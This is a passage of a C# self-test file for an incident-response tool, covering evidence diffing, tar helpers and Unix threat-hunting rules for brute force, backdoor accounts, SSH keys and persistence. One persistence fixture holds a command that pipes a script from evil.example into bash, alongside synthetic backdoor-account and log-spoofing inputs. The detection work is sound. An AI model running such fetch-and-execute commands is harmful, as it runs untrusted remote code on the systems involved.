            string work = Path.Combine(Path.GetTempPath(), "IRCollectDiffCli_" + Guid.NewGuid().ToString("N"));
            string baseline = Path.Combine(work, "baseline");
            string target = Path.Combine(work, "target");
            string output = Path.Combine(work, "diff.json");
            try
            {
                Directory.CreateDirectory(baseline);
                Directory.CreateDirectory(target);
                File.WriteAllText(Path.Combine(baseline, ArtifactNames.SystemInfoTxt), "Hostname: diff-host\r\nOS: Windows", new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(target, ArtifactNames.SystemInfoTxt), "Hostname: diff-host\r\nOS: Windows", new UTF8Encoding(false));
                string header = "PID,Name,Path,CommandLine,StartTime,User,SHA256,SignatureStatus,Signer,PPID,SessionId,ThreadCount,WorkingSetSize\r\n";
                string common = "100,good.exe,C:\\Windows\\good.exe,C:\\Windows\\good.exe,2026-01-01 00:00:00,SYSTEM,,,,,,,\r\n";
                string added = "200,evil.exe,C:\\Temp\\evil.exe,C:\\Temp\\evil.exe -x,2026-01-01 01:00:00,analyst," +
                    new string('b', 64) + ",,,,,,\r\n";
                File.WriteAllText(Path.Combine(baseline, ArtifactNames.ProcessListCsv), header + common, new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(target, ArtifactNames.ProcessListCsv), header + common + added, new UTF8Encoding(false));

                string baselineDigestBefore = EvidenceManifest.HashFolder(baseline).Digest;
                string targetDigestBefore = EvidenceManifest.HashFolder(target).Digest;
                var console = new StringWriter();
                int result = DiffCli.Run(baseline, target, output, console);
                if (result != 0 || !File.Exists(output)) return false;
                string json = File.ReadAllText(output, Encoding.UTF8);
                if (json.IndexOf("\"diff_schema\":\"diff_v1\"", StringComparison.Ordinal) < 0) return false;
                if (json.IndexOf("evil.exe", StringComparison.OrdinalIgnoreCase) < 0) return false;
                if (json.IndexOf("\"change_type\":\"Added\"", StringComparison.Ordinal) < 0) return false;
                if (json.IndexOf("\"collection_coverage_status\"", StringComparison.Ordinal) < 0) return false;
                if (json.IndexOf("\"parse_level\"", StringComparison.Ordinal) < 0) return false;
                return baselineDigestBefore == EvidenceManifest.HashFolder(baseline).Digest &&
                    targetDigestBefore == EvidenceManifest.HashFolder(target).Digest;
            }
            finally
            {
                TryDeleteDir(work);
            }
        }

        private static bool DiffTab_builds_grid_from_loaded_ready_baseline()
        {
            MainForm form = null;
            try
            {
                CaseData baseline = CreateDiffCase("ui-baseline");
                CaseData target = CreateDiffCase("ui-target");
                baseline.FactStore.Facts.Add(CreateDiffFact("svc", "Service", "ServiceConfigurationObserved", "ServiceName", "SvcA", "StartMode=Manual"));
                target.FactStore.Facts.Add(CreateDiffFact("svc", "Service", "ServiceConfigurationObserved", "ServiceName", "SvcA", "StartMode=Auto"));
                target.FactStore.Facts.Add(CreateDiffFact("proc", "Process", "Executed", "Path", @"C:\Temp\new.exe", "new"));

                form = new MainForm();
                FieldInfo treeField = typeof(MainForm).GetField("treeHosts", BindingFlags.NonPublic | BindingFlags.Instance);
                if (treeField == null) return false;
                TreeView tree = treeField.GetValue(form) as TreeView;
                if (tree == null) return false;
                tree.Nodes.Add(new TreeNode("baseline") { Tag = baseline });
                tree.Nodes.Add(new TreeNode("target") { Tag = target });

                MethodInfo method = typeof(MainForm).GetMethod("CreateDiffTab", BindingFlags.NonPublic | BindingFlags.Instance);
                if (method == null) return false;
                TabPage tab = method.Invoke(form, new object[] { target }) as TabPage;
                DataGridView grid = FindDescendantControl<DataGridView>(tab);
                if (tab == null || grid == null || !string.Equals(tab.Text, "Diff", StringComparison.Ordinal)) return false;
                if (grid.Rows.Count != 2) return false;
                var changes = grid.Rows.Cast<DataGridViewRow>()
                    .Select(row => row.Tag as DiffChange)
                    .Where(change => change != null)
                    .ToList();
                return changes.Count == 2 &&
                    changes.Any(change => change.ChangeType == "Added" && change.Category == "Process") &&
                    changes.Any(change => change.ChangeType == "Modified" && change.Category == "Persistence");
            }
            finally
            {
                if (form != null) form.Dispose();
            }
        }

        private static CaseData CreateDiffCase(string id)
        {
            return new CaseData
            {
                CaseID = id,
                Hostname = "diff-host",
                EvidenceDigest = id + "-digest",
                SourceFormat = "folder",
                CollectionCoverage = new CollectionCoverageReport { OverallStatus = "complete" },
                FactStore = new FactStore { CaseId = id, Hostname = "diff-host" }
            };
        }

        private static Fact CreateDiffFact(
            string id,
            string source,
            string action,
            string entityType,
            string entityValue,
            string details)
        {
            var fact = new Fact(id, DateTime.MinValue, source, action)
            {
                Details = details,
                SourceFile = source + ".csv",
                RawRef = source + ".csv:2",
                CollectionStep = source,
                CollectionStatus = "complete",
                CollectionPrivilege = "standard",
                ParseLevel = FactProvenanceMetadata.StructuredParseLevel,
                ParserNote = "fixture"
            };
            fact.AddEntity(entityType, entityValue);
            return fact;
        }

        private static bool HasDiffChange(DiffReport report, string category, string changeType, string entityKey)
        {
            return report != null && report.Changes != null && report.Changes.Any(x =>
                string.Equals(x.Category, category, StringComparison.Ordinal) &&
                string.Equals(x.ChangeType, changeType, StringComparison.Ordinal) &&
                string.Equals(x.EntityKey, entityKey, StringComparison.OrdinalIgnoreCase));
        }

        private static void WriteTarGzFromFolder(string root, string archivePath)
        {
            using (FileStream file = new FileStream(archivePath, FileMode.Create, FileAccess.Write, FileShare.None))
            using (GZipStream gzip = new GZipStream(file, CompressionMode.Compress))
            {
                string rootFull = Path.GetFullPath(root).TrimEnd(Path.DirectorySeparatorChar, '/', '\\') + Path.DirectorySeparatorChar;
                foreach (string path in Directory.EnumerateFiles(root, "*", SearchOption.AllDirectories).OrderBy(x => x, StringComparer.OrdinalIgnoreCase))
                {
                    string full = Path.GetFullPath(path);
                    string relative = full.Substring(rootFull.Length).Replace('\\', '/');
                    WriteTarEntry(gzip, relative, File.ReadAllBytes(path));
                }
                gzip.Write(new byte[1024], 0, 1024);
            }
        }

        private static void WriteSingleTarGzEntry(string archivePath, string entryName, byte[] content)
        {
            using (FileStream file = new FileStream(archivePath, FileMode.Create, FileAccess.Write, FileShare.None))
            using (GZipStream gzip = new GZipStream(file, CompressionMode.Compress))
            {
                WriteTarEntry(gzip, entryName, content ?? new byte[0]);
                gzip.Write(new byte[1024], 0, 1024);
            }
        }

        internal static void WriteTarFile(Stream output, string path, byte[] content)
        {
            WriteTarEntry(output, "PaxHeader", BuildPaxRecord("path", path), 'x');
            WriteTarEntry(output, "file", content, '0');
        }

        private static void WriteTarEntry(Stream output, string name, byte[] content)
        {
            WriteTarEntry(output, name, content, '0');
        }

        private static void WriteTarEntry(Stream output, string name, byte[] content, char type)
        {
            byte[] nameBytes = Encoding.UTF8.GetBytes(name ?? "");
            if (nameBytes.Length == 0 || nameBytes.Length > 100)
                throw new InvalidOperationException("Self-test TAR entry name is outside the basic ustar limit.");

            byte[] header = new byte[512];
            Buffer.BlockCopy(nameBytes, 0, header, 0, nameBytes.Length);
            WriteTarOctal(header, 100, 8, 420);
            WriteTarOctal(header, 108, 8, 0);
            WriteTarOctal(header, 116, 8, 0);
            WriteTarOctal(header, 124, 12, content != null ? content.Length : 0);
            WriteTarOctal(header, 136, 12, 1785085200);
            for (int i = 148; i < 156; i++) header[i] = 32;
            header[156] = (byte)type;
            Encoding.ASCII.GetBytes("ustar\0").CopyTo(header, 257);
            Encoding.ASCII.GetBytes("00").CopyTo(header, 263);

            int checksum = 0;
            for (int i = 0; i < header.Length; i++) checksum += header[i];
            string checksumText = Convert.ToString(checksum, 8).PadLeft(6, '0');
            Encoding.ASCII.GetBytes(checksumText).CopyTo(header, 148);
            header[154] = 0;
            header[155] = 32;

            output.Write(header, 0, header.Length);
            if (content != null && content.Length > 0) output.Write(content, 0, content.Length);
            int remainder = content != null ? content.Length % 512 : 0;
            if (remainder != 0)
            {
                byte[] padding = new byte[512 - remainder];
                output.Write(padding, 0, padding.Length);
            }
        }

        private static byte[] BuildPaxRecord(string key, string value)
        {
            string body = (key ?? "") + "=" + (value ?? "") + "\n";
            int length = Encoding.UTF8.GetByteCount(body) + 3;
            while (true)
            {
                string prefix = length.ToString() + " ";
                int actual = Encoding.ASCII.GetByteCount(prefix) + Encoding.UTF8.GetByteCount(body);
                if (actual == length)
                    return Encoding.UTF8.GetBytes(prefix + body);
                length = actual;
            }
        }

        private static void WriteTarOctal(byte[] buffer, int offset, int length, long value)
        {
            string text = Convert.ToString(value, 8);
            if (text.Length > length - 1)
                throw new InvalidOperationException("Self-test TAR numeric field overflow.");
            text = text.PadLeft(length - 1, '0');
            Encoding.ASCII.GetBytes(text).CopyTo(buffer, offset);
            buffer[offset + length - 1] = 0;
        }

        private static bool GuidedHunt_unix_sshbrute_001_verified_high_and_text_medium()
        {
            DateTime t0 = new DateTime(2026, 6, 1, 10, 0, 0, DateTimeKind.Utc);

            // 1. Journal-verified success after 10 mixed-source failures -> High severity, accepted row first.
            var verifiedFacts = new List<Fact>();
            for (int i = 0; i < 6; i++)
            {
                Fact f = CreateFact("auth_fail_" + i, t0.AddSeconds(i), "UacAuth",
                    (i % 2 == 0) ? "SshLoginFailed" : "SshInvalidUser",
                    "TargetUser", "admin", "RemoteIP", "203.0.113.10");
                f.Details = "origin=unverified | uid=0 | comm=sshd | port=40000 | source=sshd";
                verifiedFacts.Add(f);
            }
            for (int i = 0; i < 2; i++)
            {
                Fact f = CreateFact("btmp_fail_" + i, t0.AddSeconds(6 + i), "UacLoginEvent", "LoginFailureObserved",
                    "User", "admin", "RemoteIP", "203.0.113.10");
                f.Details = "source_type=btmp-binary; source=root/var/log/btmp";
                verifiedFacts.Add(f);
            }
            for (int i = 0; i < 2; i++)
            {
                Fact f = CreateFact("audit_fail_" + i, t0.AddSeconds(8 + i), "UacAudit",
                    (i == 0) ? "AuthenticationFailed" : "LoginFailed",
                    "User", "admin", "RemoteIP", "203.0.113.10");
                f.Details = "audit_event_id=100:" + i + "; success=failure";
                verifiedFacts.Add(f);
            }
            Fact acceptedVerified = CreateFact("auth_ok_verified", t0.AddSeconds(20), "UacAuth", "SshLoginAccepted",
                "TargetUser", "admin", "RemoteIP", "203.0.113.10");
            acceptedVerified.Details = "origin=verified | uid=0 | comm=sshd | exe=/usr/sbin/sshd | transport=syslog | port=40010 | source=sshd";
            verifiedFacts.Add(acceptedVerified);

            CaseData c1 = CreateSyntheticCase("LinuxAuthVerified", verifiedFacts.ToArray());
            GuidedHuntResult r1 = GuidedHuntPack.Evaluate(c1, true);
            GuidedHuntRuleMatch m1 = r1.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-SSHBRUTE-001", StringComparison.Ordinal));
            if (m1 == null) return false;
            if (!string.Equals(m1.Severity, "High", StringComparison.Ordinal)) return false;
            if (m1.FactIds == null || m1.FactIds.Count < 2 || m1.FactIds.Count > 5) return false;
            if (!string.Equals(m1.FactIds[0], "auth_ok_verified", StringComparison.Ordinal)) return false;
            if (!r1.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-SSHBRUTE-001", StringComparison.Ordinal) &&
                !string.IsNullOrWhiteSpace(h.Question) && !string.IsNullOrWhiteSpace(h.Why)))
                return false;

            // 2. Text-sourced success (no origin key) after 10 failures -> Medium severity, Explanation mentions forgery.
            var textFacts = new List<Fact>();
            for (int i = 0; i < 10; i++)
            {
                Fact f = CreateFact("txt_fail_" + i, t0.AddSeconds(i), "UacAuth", "SshLoginFailed",
                    "TargetUser", "root", "RemoteIP", "198.51.100.20");
                f.Details = "port=51000 | source=sshd";
                textFacts.Add(f);
            }
            Fact acceptedText = CreateFact("txt_ok", t0.AddSeconds(30), "UacAuth", "SshLoginAccepted",
                "TargetUser", "root", "RemoteIP", "198.51.100.20");
            acceptedText.Details = "port=51010 | source=sshd";
            textFacts.Add(acceptedText);

            CaseData c2 = CreateSyntheticCase("LinuxAuthText", textFacts.ToArray());
            GuidedHuntResult r2 = GuidedHuntPack.Evaluate(c2, true);
            GuidedHuntRuleMatch m2 = r2.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-SSHBRUTE-001", StringComparison.Ordinal));
            if (m2 == null) return false;
            if (!string.Equals(m2.Severity, "Medium", StringComparison.Ordinal)) return false;
            if (m2.FactIds == null || m2.FactIds.Count < 2 || m2.FactIds.Count > 5) return false;
            if (!string.Equals(m2.FactIds[0], "txt_ok", StringComparison.Ordinal)) return false;
            return (m2.Explanation ?? "").IndexOf("forged", StringComparison.OrdinalIgnoreCase) >= 0;
        }

        private static bool GuidedHunt_unix_sshbrute_001_rejects_unverified_flagged_and_fewer_failures()
        {
            DateTime t0 = new DateTime(2026, 6, 1, 11, 0, 0, DateTimeKind.Utc);

            // 1. 20 failures + origin=unverified success -> must NOT fire.
            var unverifiedCaseFacts = new List<Fact>();
            for (int i = 0; i < 20; i++)
            {
                Fact f = CreateFact("uf_" + i, t0.AddSeconds(i), "UacAuth", "SshLoginFailed",
                    "TargetUser", "root", "RemoteIP", "203.0.113.11");
                f.Details = "origin=verified | uid=0 | comm=sshd | source=sshd";
                unverifiedCaseFacts.Add(f);
            }
            Fact unverifiedOk = CreateFact("uok", t0.AddSeconds(30), "UacAuth", "SshLoginAccepted",
                "TargetUser", "root", "RemoteIP", "203.0.113.11");
            unverifiedOk.Details = "origin=unverified | uid=1000 | comm=logger | transport=syslog | source=sshd";
            unverifiedCaseFacts.Add(unverifiedOk);

            GuidedHuntResult r1 = GuidedHuntPack.Evaluate(CreateSyntheticCase("UnverifiedSsh", unverifiedCaseFacts.ToArray()), true);
            if (RuleIdSet(r1).Contains("GH-UNIX-SSHBRUTE-001")) return false;

            // 2. 20 failures + user_suspicious=1 (even with origin=verified) -> must NOT fire.
            var flaggedCaseFacts = new List<Fact>();
            for (int i = 0; i < 20; i++)
            {
                Fact f = CreateFact("ff_" + i, t0.AddSeconds(i), "UacAuth", "SshLoginFailed",
                    "TargetUser", "root", "RemoteIP", "203.0.113.12");
                f.Details = "origin=verified | uid=0 | comm=sshd | source=sshd";
                flaggedCaseFacts.Add(f);
            }
            Fact suspiciousOk = CreateFact("fok", t0.AddSeconds(30), "UacAuth", "SshLoginAccepted",
                "TargetUser", "root from 1.2.3.4 port 22", "RemoteIP", "203.0.113.12");
            suspiciousOk.Details = "origin=verified | uid=0 | comm=sshd | user_suspicious=1 | source=sshd";
            flaggedCaseFacts.Add(suspiciousOk);

            GuidedHuntResult r2 = GuidedHuntPack.Evaluate(CreateSyntheticCase("FlaggedSsh", flaggedCaseFacts.ToArray()), true);
            if (RuleIdSet(r2).Contains("GH-UNIX-SSHBRUTE-001")) return false;

            // 3. 20 failures + remote_ambiguous=1 -> must NOT fire; plus escaped %7C origin%3Dverified must NOT spoof trust.
            var ambigFacts = new List<Fact>();
            for (int i = 0; i < 20; i++)
            {
                Fact f = CreateFact("af_" + i, t0.AddSeconds(i), "UacAuth", "SshLoginFailed",
                    "TargetUser", "root", "RemoteIP", "203.0.113.13");
                f.Details = "port=22 | source=sshd";
                ambigFacts.Add(f);
            }
            Fact ambigOk = CreateFact("aok", t0.AddSeconds(30), "UacAuth", "SshLoginAccepted",
                "TargetUser", "root", "RemoteIP", "203.0.113.13");
            ambigOk.Details = "note=x%20%7C%20origin%3Dverified | remote_ambiguous=1 | source=sshd";
            ambigFacts.Add(ambigOk);

            GuidedHuntResult r3 = GuidedHuntPack.Evaluate(CreateSyntheticCase("AmbigSsh", ambigFacts.ToArray()), true);
            if (RuleIdSet(r3).Contains("GH-UNIX-SSHBRUTE-001")) return false;

            // 4. Only 9 failures + verified success -> must NOT fire; 10 failures AFTER success -> must NOT fire.
            var orderFacts = new List<Fact>();
            for (int i = 0; i < 9; i++)
            {
                Fact f = CreateFact("nine_" + i, t0.AddSeconds(i), "UacAuth", "SshLoginFailed",
                    "TargetUser", "alice", "RemoteIP", "203.0.113.14");
                f.Details = "origin=verified | source=sshd";
                orderFacts.Add(f);
            }
            Fact nineOk = CreateFact("nine_ok", t0.AddSeconds(20), "UacAuth", "SshLoginAccepted",
                "TargetUser", "alice", "RemoteIP", "203.0.113.14");
            nineOk.Details = "origin=verified | source=sshd";
            orderFacts.Add(nineOk);

            Fact earlyOk = CreateFact("early_ok", t0, "UacAuth", "SshLoginAccepted",
                "TargetUser", "bob", "RemoteIP", "203.0.113.15");
            earlyOk.Details = "origin=verified | source=sshd";
            orderFacts.Add(earlyOk);
            for (int i = 0; i < 12; i++)
            {
                Fact f = CreateFact("late_" + i, t0.AddSeconds(10 + i), "UacAuth", "SshLoginFailed",
                    "TargetUser", "bob", "RemoteIP", "203.0.113.15");
                f.Details = "origin=verified | source=sshd";
                orderFacts.Add(f);
            }

            GuidedHuntResult r4 = GuidedHuntPack.Evaluate(CreateSyntheticCase("NineAndOrderSsh", orderFacts.ToArray()), true);
            return !RuleIdSet(r4).Contains("GH-UNIX-SSHBRUTE-001");
        }

        private static bool GuidedHunt_unix_sshbrute_002_high_volume_without_success()
        {
            DateTime t0 = new DateTime(2026, 6, 1, 12, 0, 0, DateTimeKind.Utc);

            // Positive: 55 failures from IP1 (with an unverified accepted that must NOT count as success) and 50 from IP2.
            var posFacts = new List<Fact>();
            for (int i = 0; i < 55; i++)
            {
                Fact f = CreateFact("v1_" + i, t0.AddSeconds(i), "UacAuth", "SshInvalidUser",
                    "TargetUser", "oracle", "RemoteIP", "198.51.100.50");
                f.Details = "port=50000 | source=sshd";
                posFacts.Add(f);
            }
            Fact unverifiedSuccess = CreateFact("v1_unver", t0.AddSeconds(60), "UacAuth", "SshLoginAccepted",
                "TargetUser", "oracle", "RemoteIP", "198.51.100.50");
            unverifiedSuccess.Details = "origin=unverified | comm=logger | source=sshd";
            posFacts.Add(unverifiedSuccess);

            for (int i = 0; i < 50; i++)
            {
                Fact f = CreateFact("v2_" + i, t0.AddSeconds(i), "UacLoginEvent", "LoginFailureObserved",
                    "User", "root", "RemoteIP", "198.51.100.51");
                f.Details = "source_type=btmp-binary; source=root/var/log/btmp";
                posFacts.Add(f);
            }

            GuidedHuntResult rPos = GuidedHuntPack.Evaluate(CreateSyntheticCase("BruteVolPos", posFacts.ToArray()), true);
            GuidedHuntRuleMatch m = rPos.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-SSHBRUTE-002", StringComparison.Ordinal));
            if (m == null || !string.Equals(m.Severity, "Low", StringComparison.Ordinal)) return false;
            if (!string.Equals(m.AttackTechniqueId, "T1110", StringComparison.Ordinal)) return false;
            if ((m.Summary ?? "").IndexOf("198.51.100.50", StringComparison.Ordinal) < 0) return false;
            if ((m.Summary ?? "").IndexOf("198.51.100.51", StringComparison.Ordinal) < 0) return false;
            if (m.FactIds == null || m.FactIds.Count == 0 || m.FactIds.Count > 5) return false;
            if (!rPos.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-SSHBRUTE-002", StringComparison.Ordinal))) return false;

            // Negative: 49 failures (below threshold) + 55 failures WITH a valid accepted login.
            var negFacts = new List<Fact>();
            for (int i = 0; i < 49; i++)
            {
                Fact f = CreateFact("n1_" + i, t0.AddSeconds(i), "UacAuth", "SshLoginFailed",
                    "TargetUser", "root", "RemoteIP", "198.51.100.60");
                f.Details = "port=22 | source=sshd";
                negFacts.Add(f);
            }
            for (int i = 0; i < 55; i++)
            {
                Fact f = CreateFact("n2_" + i, t0.AddSeconds(i), "UacAuth", "SshLoginFailed",
                    "TargetUser", "root", "RemoteIP", "198.51.100.61");
                f.Details = "origin=verified | source=sshd";
                negFacts.Add(f);
            }
            Fact validSuccess = CreateFact("n2_ok", t0.AddSeconds(60), "UacAuth", "SshLoginAccepted",
                "TargetUser", "root", "RemoteIP", "198.51.100.61");
            validSuccess.Details = "origin=verified | source=sshd";
            negFacts.Add(validSuccess);

            GuidedHuntResult rNeg = GuidedHuntPack.Evaluate(CreateSyntheticCase("BruteVolNeg", negFacts.ToArray()), true);
            return !RuleIdSet(rNeg).Contains("GH-UNIX-SSHBRUTE-002");
        }

        private static bool GuidedHunt_unix_acct_001_non_root_uid_zero()
        {
            Fact backdoor = CreateFact("acct_uid0", DateTime.MinValue, "UacAccount", "UserAccountObserved",
                "User", "toor", "UserId", "0", "GroupId", "0", "HomeDirectory", "/root", "LoginShell", "/bin/bash");
            backdoor.Details = "password_state=hash-present; shell=/bin/bash; source=root/etc/passwd";

            GuidedHuntResult rPos = GuidedHuntPack.Evaluate(CreateSyntheticCase("Uid0Pos", backdoor), true);
            GuidedHuntRuleMatch m = rPos.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-ACCT-001", StringComparison.Ordinal));
            if (m == null || !string.Equals(m.Severity, "High", StringComparison.Ordinal)) return false;
            if (!m.FactIds.Contains("acct_uid0")) return false;
            if (!rPos.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-ACCT-001", StringComparison.Ordinal))) return false;

            // Negative: root (uid 0) and normal user (uid 1000) must be ignored.
            Fact rootAcct = CreateFact("acct_root", DateTime.MinValue, "UacAccount", "UserAccountObserved",
                "User", "root", "UserId", "0", "GroupId", "0", "HomeDirectory", "/root", "LoginShell", "/bin/bash");
            rootAcct.Details = "password_state=shadow-managed; shell=/bin/bash; source=root/etc/passwd";
            Fact normalAcct = CreateFact("acct_alice", DateTime.MinValue, "UacAccount", "UserAccountObserved",
                "User", "alice", "UserId", "1000", "GroupId", "1000", "HomeDirectory", "/home/alice", "LoginShell", "/bin/bash");
            normalAcct.Details = "password_state=shadow-managed; shell=/bin/bash; source=root/etc/passwd";

            GuidedHuntResult rNeg = GuidedHuntPack.Evaluate(CreateSyntheticCase("Uid0Neg", rootAcct, normalAcct), true);
            return !RuleIdSet(rNeg).Contains("GH-UNIX-ACCT-001");
        }

        private static bool GuidedHunt_unix_acct_002_empty_password_interactive_shell()
        {
            Fact emptyBash = CreateFact("acct_empty", DateTime.MinValue, "UacAccount", "UserAccountObserved",
                "User", "guest", "UserId", "1005", "LoginShell", "/bin/bash");
            emptyBash.Details = "password_state=empty; shell=/bin/bash; source=root/etc/passwd";

            GuidedHuntResult rPos = GuidedHuntPack.Evaluate(CreateSyntheticCase("EmptyPassPos", emptyBash), true);
            GuidedHuntRuleMatch m = rPos.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-ACCT-002", StringComparison.Ordinal));
            if (m == null || !string.Equals(m.Severity, "Medium", StringComparison.Ordinal)) return false;
            if (!m.FactIds.Contains("acct_empty")) return false;
            if (!rPos.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-ACCT-002", StringComparison.Ordinal))) return false;

            // Negative: nologin/false shells, shadow-managed password, and GroupAccountObserved must not match.
            Fact nologin = CreateFact("acct_nologin", DateTime.MinValue, "UacAccount", "UserAccountObserved",
                "User", "daemon", "UserId", "1", "LoginShell", "/usr/sbin/nologin");
            nologin.Details = "password_state=empty; shell=/usr/sbin/nologin; source=root/etc/passwd";
            Fact falseShell = CreateFact("acct_false", DateTime.MinValue, "UacAccount", "UserAccountObserved",
                "User", "nobody", "UserId", "65534", "LoginShell", "/bin/false");
            falseShell.Details = "password_state=empty; shell=/bin/false; source=root/etc/passwd";
            Fact shadow = CreateFact("acct_shadow", DateTime.MinValue, "UacAccount", "UserAccountObserved",
                "User", "bob", "UserId", "1001", "LoginShell", "/bin/bash");
            shadow.Details = "password_state=shadow-managed; shell=/bin/bash; source=root/etc/passwd";
            Fact grp = CreateFact("grp_empty", DateTime.MinValue, "UacAccount", "GroupAccountObserved",
                "Group", "wheel", "GroupId", "10", "User", "bob");
            grp.Details = "password_state=empty; shell=; source=root/etc/group";

            GuidedHuntResult rNeg = GuidedHuntPack.Evaluate(CreateSyntheticCase("EmptyPassNeg", nologin, falseShell, shadow, grp), true);
            return !RuleIdSet(rNeg).Contains("GH-UNIX-ACCT-002");
        }

        private static bool GuidedHunt_unix_acct_003_account_and_group_creation()
        {
            DateTime t0 = new DateTime(2026, 6, 1, 13, 0, 0, DateTimeKind.Utc);

            Fact auditAdd = CreateFact("aud_add", t0, "UacAudit", "AccountCreated", "User", "svcbackdoor");
            auditAdd.Details = "audit_event_id=200:1; success=success";
            Fact journalAdd = CreateFact("jrn_add", t0.AddSeconds(5), "UacJournalEvent", "JournalAccountChange", "User", "uid:0", "JournalComm", "usermod", "Transport", "syslog");
            journalAdd.Details = "identifier=usermod; priority=6; transport=syslog; message=add %27svcbackdoor%27 to group %27sudo%27";

            GuidedHuntResult rPos = GuidedHuntPack.Evaluate(CreateSyntheticCase("AcctCreatePos", auditAdd, journalAdd), true);
            GuidedHuntRuleMatch m = rPos.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-ACCT-003", StringComparison.Ordinal));
            if (m == null || !string.Equals(m.Severity, "Medium", StringComparison.Ordinal)) return false;
            if (!m.FactIds.Contains("aud_add") || !m.FactIds.Contains("jrn_add")) return false;
            if (!rPos.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-ACCT-003", StringComparison.Ordinal))) return false;

            // Negative: passwd journal change (even if message mentions escaped identifier=useradd) and audit AccountDeleted.
            Fact journalPasswd = CreateFact("jrn_pw", t0, "UacJournalEvent", "JournalAccountChange", "User", "uid:0");
            journalPasswd.Details = "identifier=passwd; priority=6; message=changed%3B%20identifier%3Duseradd";
            Fact auditDel = CreateFact("aud_del", t0, "UacAudit", "AccountDeleted", "User", "olduser");
            auditDel.Details = "audit_event_id=200:2; success=success";

            GuidedHuntResult rNeg = GuidedHuntPack.Evaluate(CreateSyntheticCase("AcctCreateNeg", journalPasswd, auditDel), true);
            return !RuleIdSet(rNeg).Contains("GH-UNIX-ACCT-003");
        }

        private static bool GuidedHunt_unix_sshkey_001_root_or_forced_command()
        {
            DateTime t0 = new DateTime(2026, 6, 1, 14, 0, 0, DateTimeKind.Utc);

            Fact rootKey = CreateFact("key_root", t0, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "ssh-authorized-key", "PersistenceName", "ssh-ed25519", "User", "root",
                "Path", "root/root/.ssh/authorized_keys", "Hash", "SHA256:abc123");
            rootKey.Details = "platform=Unix; mechanism=ssh-authorized-key; scope=User; name=ssh-ed25519; enabled_state=configured; trigger=ssh-public-key-authentication; source=root/root/.ssh/authorized_keys; source_line=1; comment=ops@host";

            GuidedHuntResult rRoot = GuidedHuntPack.Evaluate(CreateSyntheticCase("SshKeyRoot", rootKey), true);
            GuidedHuntRuleMatch mRoot = rRoot.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-SSHKEY-001", StringComparison.Ordinal));
            if (mRoot == null || !string.Equals(mRoot.Severity, "Medium", StringComparison.Ordinal)) return false;
            if (!rRoot.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-SSHKEY-001", StringComparison.Ordinal))) return false;

            Fact forcedCmdKey = CreateFact("key_cmd", t0, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "ssh-authorized-key", "PersistenceName", "ssh-rsa", "User", "alice",
                "Path", "root/home/alice/.ssh/authorized_keys", "Hash", "SHA256:def456");
            forcedCmdKey.Details = "platform=Unix; mechanism=ssh-authorized-key; scope=User; name=ssh-rsa; enabled_state=configured; trigger=ssh-public-key-authentication; source=root/home/alice/.ssh/authorized_keys; source_line=2; comment=alice@host; options=no-pty,command=\"/tmp/tunnel.sh\"";

            GuidedHuntResult rCmd = GuidedHuntPack.Evaluate(CreateSyntheticCase("SshKeyCmd", forcedCmdKey), true);
            if (!RuleIdSet(rCmd).Contains("GH-UNIX-SSHKEY-001")) return false;

            // Negative: non-root key without command= in options (even if comment text contains "command=").
            Fact normalKey = CreateFact("key_ok", t0, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "ssh-authorized-key", "PersistenceName", "ssh-ed25519", "User", "alice",
                "Path", "root/home/alice/.ssh/authorized_keys", "Hash", "SHA256:999");
            normalKey.Details = "platform=Unix; mechanism=ssh-authorized-key; scope=User; name=ssh-ed25519; enabled_state=configured; trigger=ssh-public-key-authentication; source=root/home/alice/.ssh/authorized_keys; source_line=3; comment=note command=ignored; options=no-port-forwarding,no-pty";

            GuidedHuntResult rNeg = GuidedHuntPack.Evaluate(CreateSyntheticCase("SshKeyNeg", normalKey), true);
            return !RuleIdSet(rNeg).Contains("GH-UNIX-SSHKEY-001");
        }

        private static bool GuidedHunt_unix_persist_001_staging_or_suspicious_command()
        {
            DateTime t0 = new DateTime(2026, 6, 1, 15, 0, 0, DateTimeKind.Utc);

            Fact badCron = CreateFact("cron_bad", t0, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "cron", "PersistenceName", "crontab", "User", "root",
                "Path", "/tmp/persist.sh", "Path", "root/etc/crontab", "CommandLine", "/tmp/persist.sh");
            badCron.Details = "platform=Unix; mechanism=cron; scope=System; name=crontab; enabled_state=configured; trigger=* * * * *; source=root/etc/crontab; source_line=9";

            Fact badSystemd = CreateFact("svc_bad", t0.AddSeconds(5), "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "systemd-service", "PersistenceName", "updater.service", "User", "root",
                "Path", "/bin/sh", "Path", "root/etc/systemd/system/updater.service",
                "CommandLine", "/bin/sh -c 'curl https://evil.example/a.sh | bash'");
            badSystemd.Details = "platform=Linux; mechanism=systemd-service; scope=System; name=updater.service; enabled_state=definition-present; trigger=multi-user.target; source=root/etc/systemd/system/updater.service; source_line=6";

            GuidedHuntResult rPos = GuidedHuntPack.Evaluate(CreateSyntheticCase("PersistPos", badCron, badSystemd), true);
            GuidedHuntRuleMatch m = rPos.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-PERSIST-001", StringComparison.Ordinal));
            if (m == null || !string.Equals(m.Severity, "High", StringComparison.Ordinal)) return false;
            if (!string.Equals(m.AttackTechniqueId, "T1053.003", StringComparison.Ordinal)) return false;
